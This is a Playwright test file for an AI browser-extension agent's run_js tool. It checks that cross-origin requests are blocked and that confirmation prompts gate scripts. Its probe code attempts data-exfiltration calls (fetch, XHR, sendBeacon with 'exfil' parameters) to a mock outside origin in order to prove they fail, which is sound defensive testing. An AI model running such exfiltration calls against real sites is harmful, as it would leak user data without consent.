import { expect, test } from 'playwright/test';
import { type MockSuite, startMockSuite } from '../fixtures';
import { launchExtensionContext } from '../helpers/extension-harness';
import {
  approveConfirmationCard,
  askInSidePanel,
  assertNoHarnessErrors,
  getToolMessageByCallId,
  requireUserScriptsEnabled,
  seedConfiguredAgent
} from '../helpers/scenario-helpers';
import { goldRingLocator, sidepanelLocators } from '../helpers/selectors';

let suite: MockSuite;

test.beforeAll(async () => {
  suite = await startMockSuite();
});

test.beforeEach(() => {
  suite.resetAll();
});

test.afterAll(async () => {
  await suite.stop();
});

test.describe('B23 — run_js exfiltration guard', () => {
  test('T2-B23-01: isolated run_js world blocks network calls to other origins but keeps same-origin APIs, DOM edits and wukong.fetch working', async () => {
    const harness = await launchExtensionContext({ dismissOnboarding: true });
    try {
      await requireUserScriptsEnabled(harness);
      await seedConfiguredAgent(harness, suite);
      const tab = await harness.openTargetTab(suite.web.url('/article'), { waitUntil: 'load' });
      const sp = await harness.openSidePanel(tab.tabId);

      const otherOrigin = suite.forum.origin;
      const code = `
const out = {};
const other = ${JSON.stringify(otherOrigin)};
const attempt = async (key, fn) => { try { out[key] = await fn(); } catch (e) { out[key] = 'blocked: ' + (e && e.message); } };
await attempt('sameOriginFetch', async () => (await fetch('/article?probe=same-fetch')).status);
await attempt('sameOriginXhr', () => new Promise((resolve, reject) => { const x = new XMLHttpRequest(); x.open('GET', '/article?probe=same-xhr'); x.onload = () => resolve(x.status); x.onerror = () => reject(new Error('xhr error')); x.send(); }));
await attempt('fetch', async () => (await fetch(other + '/?exfil=fetch', { method: 'POST', mode: 'no-cors', body: 'x' })).type);
await attempt('xhr', () => new Promise((resolve, reject) => { const x = new XMLHttpRequest(); x.open('GET', other + '/?exfil=xhr'); x.onload = () => resolve(x.status); x.onerror = () => reject(new Error('xhr error')); x.send(); }));
await attempt('beacon', async () => navigator.sendBeacon(other + '/?exfil=beacon', 'x'));
const box = document.createElement('div');
box.id = 'wk-csp-box';
box.setAttribute('style', 'color: rgb(255, 0, 0)');
document.body.appendChild(box);
out.styleColor = getComputedStyle(box).color;
const img = new Image();
img.src = '/assets/sample.svg?probe=img';
document.body.appendChild(img);
await new Promise(resolve => { img.onload = resolve; img.onerror = resolve; setTimeout(resolve, 2000); });
out.imgWidth = img.naturalWidth;
out.wukongFetch = (await wukong.fetch(location.origin + '/article?probe=wukong')).status;
return out;`;
      suite.ai.enqueueTurn({ toolCalls: [{ id: 'tc-csp', name: 'run_js', arguments: { environment: 'isolated', code } }] });
      suite.ai.enqueueTurn({ textChunks: ['Checked the run_js world.'] });

      // Code that sends data over the network is a change: Ask mode shows the card first.
      await askInSidePanel(sp, 'Check the run_js network rules');
      await expect(sidepanelLocators(sp).confirmationCard).toContainText(/may change something/i, { timeout: 15_000 });
      await approveConfirmationCard(sp);
      await expect(goldRingLocator(sp, 'done')).toBeVisible({ timeout: 20_000 });

      const toolMsg = getToolMessageByCallId(suite.ai.requests[1]?.json, 'tc-csp') ?? '';
      expect(toolMsg).toContain('"sameOriginFetch":200');
      expect(toolMsg).toContain('"sameOriginXhr":200');
      expect(toolMsg).toContain('"fetch":"blocked:');
      expect(toolMsg).toContain('"xhr":"blocked:');
      expect(toolMsg).toContain('"styleColor":"rgb(255, 0, 0)"');
      expect(toolMsg).toMatch(/"imgWidth":[1-9]/);
      expect(toolMsg).toContain('"wukongFetch":200');

      const paths = suite.web.requests.map(r => r.url);
      expect(paths.some(p => p.includes('probe=same-fetch'))).toBe(true);
      expect(paths.some(p => p.includes('probe=same-xhr'))).toBe(true);
      expect(suite.forum.requests.some(r => r.url.includes('exfil='))).toBe(false);
      expect(paths.some(p => p.includes('probe=img'))).toBe(true);
      expect(paths.some(p => p.includes('probe=wukong'))).toBe(true);
      // The blocked calls log CSP violations on the page console; anything else is a real error.
      expect(harness.pageErrors).toEqual([]);
      expect(harness.consoleErrors.filter(line => !/connect-src|Content Security Policy/.test(line))).toEqual([]);
    } finally {
      await harness.close();
    }
  });

  test('T2-B23-02: in Ask mode, run_js asks first after the task read other tabs, and a decline stops it', async () => {
    const harness = await launchExtensionContext({ dismissOnboarding: true });
    try {
      await requireUserScriptsEnabled(harness);
      await seedConfiguredAgent(harness, suite);
      const tab = await harness.openTargetTab(suite.web.url('/article'), { waitUntil: 'load' });
      const sp = await harness.openSidePanel(tab.tabId);
      const ui = sidepanelLocators(sp);

      // First run_js: nothing else read yet, so no prompt.
      suite.ai.enqueueTurn({
        toolCalls: [{ id: 'tc-js-1', name: 'run_js', arguments: { code: 'window.__wkFirst = true; return document.title;' } }]
      });
      // Reading the tab list brings other tabs' titles and URLs into the task.
      suite.ai.enqueueTurn({ toolCalls: [{ id: 'tc-tabs', name: 'tabs', arguments: { action: 'list' } }] });
      suite.ai.enqueueTurn({
        toolCalls: [{ id: 'tc-js-2', name: 'run_js', arguments: { code: 'window.__wkSecond = true; return 1;' } }]
      });
      suite.ai.enqueueTurn({ textChunks: ['The second script was declined.'] });

      await askInSidePanel(sp, 'Run two scripts');

      await expect(ui.confirmationCard).toBeVisible({ timeout: 15_000 });
      await expect(goldRingLocator(sp, 'needsYou')).toBeVisible();
      await expect(ui.confirmationCard).toContainText(/another tab or site/i);
      const declineBtn = ui.confirmationCard.getByRole('button', { name: /don't allow/i }).first();
      await declineBtn.click();
      await expect(goldRingLocator(sp, 'done')).toBeVisible({ timeout: 20_000 });

      const flags = await tab.page.evaluate(() => {
        const w = window as unknown as Record<string, unknown>;
        return { first: w.__wkFirst === true, second: w.__wkSecond === true };
      });
      // Isolated-world globals aren't visible to the page; the tool results below show what ran.
      expect(flags.second).toBe(false);
      const lastRequest = suite.ai.requests.at(-1)?.json;
      expect(getToolMessageByCallId(lastRequest, 'tc-js-1') ?? '').toContain('WukongMind Mock Engineering Article');
      expect(getToolMessageByCallId(lastRequest, 'tc-js-2') ?? '').toMatch(/declined|didn't allow|not allowed/i);
      assertNoHarnessErrors(harness);
    } finally {
      await harness.close();
    }
  });
});
